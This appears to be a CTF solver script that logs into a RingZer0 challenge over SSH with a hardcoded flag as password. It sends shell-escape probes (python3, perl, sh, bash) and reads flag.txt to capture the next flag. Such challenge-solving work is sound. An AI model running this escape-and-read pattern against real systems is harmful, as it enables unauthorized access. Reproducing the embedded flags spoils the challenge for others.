#!/usr/bin/env python3
import os
import re
import sys
import time

import paramiko


HOST = "challenges.ringzer0ctf.com"
PORT = 10221
USER = "level4"
PASSWORD = "FLAG-s9wXyc9WKx1X6N9G68fCR0M78sx09D3j"
FLAG_RE = re.compile(r"FLAG-[A-Za-z0-9_-]+")


def read_some(chan, seconds=1.0):
    end = time.time() + seconds
    chunks = []
    while time.time() < end:
        while chan.recv_ready():
            chunks.append(chan.recv(8192).decode("utf-8", "replace"))
            end = time.time() + 0.25
        time.sleep(0.05)
    return "".join(chunks)


def main():
    nonce = os.environ.get("VERIFY_NONCE", "NO_NONCE")
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        port=PORT,
        username=USER,
        password=PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=20,
        auth_timeout=20,
        banner_timeout=20,
    )
    chan = client.invoke_shell(term="xterm", width=180, height=60)
    transcript = [f"NONCE={nonce}\n", read_some(chan, 2.0)]
    payloads = [
        "id",
        "pwd",
        "echo $0",
        "python3",
        "perl -e 'print qq(test)'",
        "sh",
        "bash",
        "cat /home/level4/flag.txt",
    ]
    for payload in payloads:
        chan.send(payload + "\n")
        transcript.append(f"\n$ {payload}\n")
        transcript.append(read_some(chan, 1.2))
    chan.close()
    client.close()
    text = "".join(transcript)
    sys.stdout.write(text)
    flags = FLAG_RE.findall(text)
    if flags:
        print(f"LEVEL4_FLAG={flags[-1]}")
    print(f"NONCE_ECHO={nonce}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
